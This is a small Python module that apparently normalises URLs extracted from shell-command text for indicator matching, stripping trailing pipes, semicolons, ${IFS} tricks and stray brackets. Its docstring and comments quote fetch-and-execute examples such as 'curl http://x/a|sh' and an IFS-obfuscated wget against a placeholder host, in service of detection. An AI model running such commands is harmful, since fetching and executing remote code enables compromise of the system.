"""Where a URL ends in text that is mostly shell commands.

``curl http://x/a|sh`` and ``wget${IFS}http://x/a${IFS}-O-`` hold the address
``http://x/a``. Taken with what follows it, the indicator matches nothing and
the same address counts as several.
"""

from __future__ import annotations

import re

#: Where a shell ends an unquoted word.
_WORD_ENDS = re.compile(r"[|;]|&&|\$\(|\$\{?IFS")


def trimmed(url: str) -> str:
    """Drop punctuation that closed the sentence or bracket around a URL."""
    while url:
        last = url[-1]
        if last in ".,;:!?'\"&":
            url = url[:-1]
        elif last in ")]}" and url.count(last) > url.count({")": "(", "]": "[", "}": "{"}[last]):
            # A closing bracket with no opener inside the URL belongs to the
            # text around it: "$(curl http://x/a)" or "[ua: … http://x/a]".
            url = url[:-1]
        else:
            break
    return url


def ended(match: re.Match, text: str, group: int = 0) -> str:
    """The URL a pattern found in ``text``, without what follows it."""
    url, start, end = match.group(group), match.start(group), match.end(group)
    if start and end < len(text) and text[start - 1] in "'\"" and text[end] == text[start - 1]:
        # In quotes of its own it may hold any of these.
        return trimmed(url)
    stop = _WORD_ENDS.search(url)
    return trimmed(url[: stop.start()] if stop else url)
